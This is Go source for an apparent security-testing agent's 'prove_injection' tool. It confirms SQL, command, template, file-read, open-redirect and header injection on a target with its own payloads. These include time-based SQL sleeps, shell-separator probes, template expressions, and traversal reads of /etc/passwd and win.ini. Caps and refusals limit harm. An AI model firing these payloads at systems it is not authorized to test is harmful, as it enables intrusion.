package tools

import (
	"cmp"
	"context"
	"encoding/json"
	"fmt"
	"html"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"time"

	"osm/internal/evidence"
)

// prove_injection proves that a value reaches the database, the server's shell, its templates or its files. osm writes every payload
// itself: they compare two numbers, multiply two numbers, wait, or read a file every system has. None changes anything.

const injectionSchema = `{"type": "function", "function": {"name": "prove_injection", "description": "Prove SQL injection, command execution, template injection, file reading, or a redirect or response header that an attacker sets. Put {{osm}} right after a value that works, e.g. /items?id=3{{osm}} or ?sort=name{{osm}} (kind sql, command, and template for text that a page is built with) or in place of a file name or address, e.g. /view?file={{osm}} (kind file), /login?next={{osm}} (kind redirect), /lang?set=en{{osm}} (kind header): osm tries its own harmless payloads there, up to 45 requests, also blind ones by time. Such a bug only counts once this says PROVEN.", "parameters": {"type": "object", "properties": {"kind": {"type": "string", "enum": ["sql", "command", "template", "file", "redirect", "header"]}, "account": {"type": "string", "description": "account, or anonymous"}, "method": {"type": "string"}, "url": {"type": "string"}, "body": {"type": "string", "description": "JSON, form or XML"}}, "required": ["kind", "account", "url"]}}}`

const slowBy = 4 // seconds a blind payload waits

type tookKey struct{} // context: where request puts how long the target took, without osm's own waiting

type injection struct {
	t            *Tools
	ctx          context.Context
	a            Account
	method       string
	url, body    string
	sent         int
	lastU, lastB string
	last         string // the answer to it
	took         time.Duration
}

// send puts payload where the marker is. page: the status and the body, without the payload and what changes by itself.
func (i *injection) send(payload string) (page string) {
	u, b, _ := place(i.url, i.body, payload)
	i.lastU, i.lastB, i.took = u, b, 0
	i.sent++
	i.last, _ = i.t.fetch(context.WithValue(i.ctx, tookKey{}, &i.took), i.a, i.method, u, b)
	page = bodyOf(i.last)
	if payload != "" {
		j, _ := json.Marshal(payload)
		for _, form := range []string{payload, html.EscapeString(payload), url.QueryEscape(payload), url.PathEscape(payload), string(j[1 : len(j)-1])} {
			page = strings.ReplaceAll(page, form, "")
		}
	}
	return status(i.last) + " " + movingRE.ReplaceAllString(page, "#")
}

// movingRE: times, tokens and counters that differ between two answers to the same request.
var movingRE = regexp.MustCompile(`\d{1,2}:\d{2}:\d{2}(\.\d+)?|\b\d+(\.\d+)? ?(ms|seconds|s)\b|\b[0-9a-fA-F-]{16,}\b|\b\d{10,}\b|[\w-]{24,}`)

func (i *injection) over() bool { return i.ctx.Err() != nil || i.t.stopped(i.url) }

// sqlEnds: how a query may go on after the value: what osm's condition is put between.
var sqlEnds = [][2]string{
	{" AND ", ""}, {"' AND ", " AND 'a'='a"}, {"%' AND ", " AND '%'='"}, {`" AND `, ` AND "a"="a`}, {"' AND ", "-- -"},
	{") AND ", " AND (1=1"}, {"') AND ", " AND ('a'='a"}, {"%') AND ", " AND ('%'='"}, {"') AND ", "-- -"}, {"')) AND ", "-- -"},
	// after a column to sort by, where a false condition makes the query fail: MySQL, MariaDB and Postgres; SQLite
	{",(CASE WHEN ", " THEN 1 ELSE (SELECT 1 UNION ALL SELECT 2) END)"}, {",(CASE WHEN ", " THEN 1 ELSE abs(-9223372036854775808) END)"},
}

// sql: a condition osm makes true or false decides what the page shows. The subselect is what only a database works out.
func (i *injection) sql() (proof, why string) {
	base := i.send("")
	if i.send("") != base {
		return i.sqlTime("the page changes by itself, so a true and a false condition can't be compared")
	}
	cond := func(e [2]string, yes bool) string {
		n := number()
		m := n
		if !yes {
			m = n + number()
		}
		return i.send(fmt.Sprintf("%s(SELECT %d)=%d%s", e[0], n, m, e[1]))
	}
	for _, e := range sqlEnds {
		if i.over() {
			return "", "stopped"
		}
		if cond(e, true) != base {
			continue
		}
		no := cond(e, false)
		if no == base {
			continue
		}
		if cond(e, true) == base && cond(e, false) == no && cond(e, true) == base && cond(e, false) == no { // six in a row is no chance
			return fmt.Sprintf("The database worked out osm's conditions: with %s(SELECT N)=N%s the page is as without it, with a false one it isn't. Three of each, with new numbers each time.", e[0], e[1]), ""
		}
	}
	return i.sqlTime("no true condition kept the page while a false one changed it. The value before {{osm}} must be one that shows a result")
}

func (i *injection) sqlTime(why string) (string, string) {
	var ps []string
	for _, q := range []string{"", "'", "')"} {
		for _, p := range []string{" AND (SELECT 1 FROM (SELECT SLEEP(%d))x)=1", " AND (SELECT 1 FROM pg_sleep(%d)) IS NOT NULL", ";WAITFOR DELAY '0:0:%d'"} {
			ps = append(ps, q+p+"-- -")
		}
	}
	if s := i.slow(ps); s != "" {
		return "The database waits as long as osm says: " + s, ""
	}
	return "", why + ", and no delay worked"
}

// slow: the first of the payloads that makes the answer wait, twice, and doesn't with a delay of 0.
func (i *injection) slow(payloads []string) string {
	i.send("")
	usual := i.took
	waits := func(p string, n int) bool {
		i.send(fmt.Sprintf(p, n))
		return i.took > usual+time.Duration(n)*time.Second-500*time.Millisecond
	}
	quick := func(p string) bool {
		i.send(fmt.Sprintf(p, 0))
		return i.took < usual+slowBy*time.Second/2
	}
	for _, p := range payloads {
		if i.over() {
			return ""
		}
		if waits(p, slowBy) && quick(p) && waits(p, slowBy+2) && quick(p) && waits(p, slowBy) {
			return fmt.Sprintf("%s took %.1f s; with 0 in place of %d, less than %d s. Three times.", fmt.Sprintf(p, slowBy), i.took.Seconds(), slowBy, slowBy/2)
		}
	}
	return ""
}

// product sends form with an expression that multiplies two numbers of osm's, twice. Only the product proves that the server worked it
// out, not an echo of what was sent. "" when it didn't come back.
func (i *injection) product(form string, expr func(a, b int64) string) (proof string) {
	for n := 0; n < 2; n++ {
		a, b := number(), number()
		c := fmt.Sprintf(form, expr(a, b))
		i.send(c)
		if !grouped(a * b).MatchString(bodyOf(i.last)) {
			return ""
		}
		proof = fmt.Sprintf("The server worked out %q and answered with %d, a number osm never sent. Twice, with new numbers.", c, a*b)
	}
	return proof
}

// grouped finds n also as a page for people writes it: 37,873,565.
func grouped(n int64) *regexp.Regexp {
	d := strconv.FormatInt(n, 10)
	re := ""
	for k := range d {
		if k > 0 && (len(d)-k)%3 == 0 {
			re += `(?:[,.'\s\x{a0}\x{202f}]|&nbsp;|&#\w+;)?`
		}
		re += d[k : k+1]
	}
	return regexp.MustCompile(re)
}

// templateForms: how template engines mark an expression, alone and after closing one that the value stands in. Tried on Jinja2, Twig, Nunjucks, Smarty,
// Mako, FreeMarker, ERB, EJS, Pug and Velocity; @(...) is Razor's, [[${...}]] Thymeleaf's.
var templateForms = []string{"{{%s}}", "${%s}", "#{%s}", "<%%= %s %%>", "#set($osm=%s)$osm", "@(%s)", "[[${%s}]]", "}}{{%s}}", "}${%s}", "%%>\n<%%= %s %%>"}

// template: the server's template engine multiplies two numbers of osm's.
func (i *injection) template() (proof, why string) {
	for _, p := range templateForms {
		if i.over() {
			return "", "stopped"
		}
		if s := i.product(p, func(a, b int64) string { return fmt.Sprintf("%d*%d", a, b) }); s != "" {
			return s, ""
		}
	}
	return "", "no template engine worked out osm's product. It may be used where nobody sees it, as in a mail"
}

// command: the server's shell multiplies two numbers of osm's.
func (i *injection) command() (proof, why string) {
	for _, p := range []string{";%s;", "|%s", "&&%s", "\n%s\n", "$(%s)", "`%s`", "';%s;'", `";%s;"`, "'|%s|'", `"|%s|"`, "&%s&"} {
		if i.over() {
			return "", "stopped"
		}
		if s := i.product(p, func(a, b int64) string {
			if p == "&%s&" { // Windows
				return fmt.Sprintf("set /a %d*%d", a, b)
			}
			return fmt.Sprintf("echo osm$((%d*%d))", a, b)
		}); s != "" {
			return s, ""
		}
	}
	if s := i.slow([]string{";sleep %d;", "|sleep %d", "$(sleep %d)", "\nsleep %d\n", "';sleep %d;'", `";sleep %d;"`}); s != "" {
		return "The server's shell waits as long as osm says: " + s, ""
	}
	return "", "no command of osm's ran, and no delay worked"
}

var (
	passwdRE = regexp.MustCompile(`root:[^:\s]*:0:0:|cm9vdDp4OjA6MD`) // also in base64, as php://filter gives it
	winIniRE = regexp.MustCompile(`(?i); for 16-bit app support`)
)

// file: a file every system has comes back, and one that can't exist, asked for in the same way, gives nothing like it.
func (i *injection) file() (proof, why string) {
	up := strings.Repeat("../", 10)
	for _, p := range []struct{ before, name, after string }{
		{up, "etc/passwd", ""}, {"/", "etc/passwd", ""}, {strings.Repeat("....//", 10), "etc/passwd", ""}, {strings.Repeat("..%2f", 10), "etc/passwd", ""},
		{up, "etc/passwd", "\x00.png"}, {"file:///", "etc/passwd", ""}, {"php://filter/convert.base64-encode/resource=/", "etc/passwd", ""},
		{strings.Repeat(`..\`, 10), `windows\win.ini`, ""}, {"C:/", "windows/win.ini", ""},
	} {
		if i.over() {
			return "", "stopped"
		}
		re := passwdRE
		if strings.Contains(p.name, "win") {
			re = winIniRE
		}
		i.send(p.before + p.name + p.after)
		if !re.MatchString(i.last) {
			continue
		}
		u, b, got, line := i.lastU, i.lastB, i.last, re.FindString(i.last)
		i.send(p.before + p.name + fmt.Sprint(number()) + p.after)
		if re.MatchString(i.last) {
			return "", "the page shows a line of that file whatever is asked for"
		}
		i.lastU, i.lastB, i.last = u, b, got
		return fmt.Sprintf("%s came back (%s); a name that doesn't exist, asked for in the same way, gave nothing like it.", p.before+p.name, line), ""
	}
	return "", "no file outside came back"
}

// redirect: the answer sends a browser to a host of osm's that can't exist. Nobody follows it.
func (i *injection) redirect() (proof, why string) {
	for _, p := range []string{"https://%s/", "//%s/", `/\%s/`, `\/\/%s/`, "https:%s/", "@%s/", ".%s/"} {
		for n := 0; ; n++ {
			if i.over() {
				return "", "stopped"
			}
			host := fmt.Sprintf("osm%d.example", number())
			i.send(fmt.Sprintf(p, host))
			to := sentTo(i.lastU, i.last)
			if to != host && (p[0] != '.' || !strings.HasSuffix(to, "."+host)) {
				break
			}
			if n == 1 {
				return fmt.Sprintf("With %q the answer sends the browser to %s, a host that osm made up. Twice, with new names.", fmt.Sprintf(p, host), to), ""
			}
		}
	}
	return "", "no answer's Location named osm's host. A redirect by the page's script or a meta tag isn't seen here: look in the page"
}

// sentTo: the host a browser goes to after this answer, "" if it stays. To a browser \ is /, and https:host is https://host from a page
// with another scheme.
func sentTo(from, answer string) string {
	if !strings.HasPrefix(status(answer), "3") {
		return ""
	}
	base, err := url.Parse(from)
	m := locationRE.FindStringSubmatch(headOf(answer))
	if err != nil || m == nil {
		return ""
	}
	to, err := base.Parse(strings.ReplaceAll(strings.TrimSpace(m[1]), `\`, "/"))
	if err != nil || to.Opaque != "" && to.Scheme == base.Scheme {
		return ""
	}
	if to.Opaque != "" {
		to, err = url.Parse(to.Scheme + "://" + to.Opaque)
		if err != nil {
			return ""
		}
	}
	return to.Hostname()
}

var locationRE = regexp.MustCompile(`(?im)^location:([^\r\n]*)`)

// headOf: the status line and headers of an answer.
func headOf(answer string) string {
	head, _, _ := strings.Cut(strings.ReplaceAll(answer, "\r\n", "\n"), "\n\n")
	return head
}

// header: a line break in the value starts a header of osm's in the answer.
func (i *injection) header() (proof, why string) {
	for _, br := range []string{"\r\n", "\n", "\r", "%0d%0a", "\u560d\u560a"} { // the last: two letters whose low bytes are a line break
		for n := 0; ; n++ {
			if i.over() {
				return "", "stopped"
			}
			h := fmt.Sprintf("X-Osm-%d: %d", number(), number())
			i.send(br + h)
			if !slices.Contains(strings.Split(headOf(i.last), "\n"), h) {
				break
			}
			if n == 1 {
				return fmt.Sprintf("After a line break (%q) the answer had %q as a header of its own. Twice, with new names.", br, h), ""
			}
		}
	}
	return "", "no line break got into the answer's headers"
}

var passwordRE = regexp.MustCompile(`(?i)(passw|pwd|pin|otp)\w*["']?\s*[=:>]\s*["']?[^&,"'\s]*(\{\{|%7B%7B)osm`)

var injectionClaims = map[string]string{
	"sql":      "SQL injection: %s can put conditions of their own in the database's query with %s %s",
	"command":  "Command execution: %s can run commands on the target's server with %s %s",
	"template": "Template injection: %s can have the target's server work out template code of their own with %s %s",
	"file":     "File reading: %s can read files of the target's server with %s %s",
	"redirect": "Open redirect: %s can make a link of the target's that leads to any site with %s %s",
	"header":   "Header injection: %s can put headers of their own in the target's answer with %s %s",
}

func (t *Tools) proveInjection(ctx context.Context, kind, name, method, rawURL, body string) Result {
	method, rawURL = strings.ToUpper(cmp.Or(method, "GET")), tidy.Replace(rawURL)
	in := method + " " + rawURL + " as " + name
	if body != "" {
		in += "\n" + body
	}
	in += "\n\nThis is a proof of kind " + kind + ": up to 45 requests with osm's own payloads, which change nothing."
	claim := injectionClaims[kind]
	probe, _, n := place(rawURL, body, "x")
	switch {
	case claim == "":
		return t.refuse(in, "kind is sql, command, template, file, redirect or header. For NoSQL and others test by hand and report a lead")
	case !headerName.MatchString(method):
		return t.refuse(in, "bad method")
	case passwordRE.MatchString(rawURL + "\n" + body):
		return t.refuse(in, "not in a password: so many wrong ones could lock the account. Try the user name")
	case t.Ask == nil && writes(method, rawURL, body):
		return t.refuse(in, "it would send this up to 45 times, which may change or delete something, and there is nobody to ask. Report it as a lead")
	case n != 1:
		return t.refuse(in, "put "+marker+" once in the url or the body: after a value that works, or for a file or a redirect in place of it")
	}
	a, err := t.login(name, probe)
	if err != nil {
		return Result{Input: in, Blocked: err.Error(), Out: "(not run: " + err.Error() + ")"}
	}
	if r, ok := t.allowed(ctx, "prove_injection", in); !ok {
		return r
	}
	if method != "GET" && method != "HEAD" {
		t.changed(rawURL, body)
	}
	i, start := &injection{t: t, ctx: ctx, a: a, method: method, url: rawURL, body: body}, time.Now()
	proof, why := map[string]func() (string, string){"sql": i.sql, "command": i.command, "template": i.template, "file": i.file, "redirect": i.redirect, "header": i.header}[kind]()
	v := evidence.Verdict{Claim: fmt.Sprintf(claim, name, method, rawURL), OK: proof != "", Reason: why}
	if u, err := url.Parse(rawURL); err == nil && kind == "redirect" {
		recordCoverage(t.coverageFile(), coverageRecord{Pattern: coveragePattern(u), Param: spotOf(rawURL, body), Class: "open-redirect", Verdict: map[bool]string{true: "PROVEN", false: "NOT PROVEN"}[v.OK]})
	}
	head := fmt.Sprintf("NOT PROVEN: %s (%d requests). It may still be there behind a filter: knowledge has bypasses; what you find that way is a lead", why, i.sent)
	if v.OK {
		enough := "\nThat is enough to report it: read no data and run nothing more there."
		if kind == "redirect" || kind == "header" {
			enough = "\nAlone this is worth little, and many programs don't accept it: show what it leads to (a login token sent along, a cookie set, a cached page), or say that it stands alone."
		}
		head = "PROVEN: " + v.Claim + chainNote(v.Claim) + "\n" + proof + enough
	}
	text := head + "\n\n--- the last request: " + method + " " + i.lastU + "\n" + i.lastB + "\n--- got\n" + t.Box.Limit(brief(i.last), 0)
	if v.OK {
		t.report(ctx, a, method, i.lastU, i.lastB, v.Claim, text)
	}
	return Result{Out: t.maskLogins(text), Input: in, Ran: true, Took: time.Since(start), Verdict: &v}
}
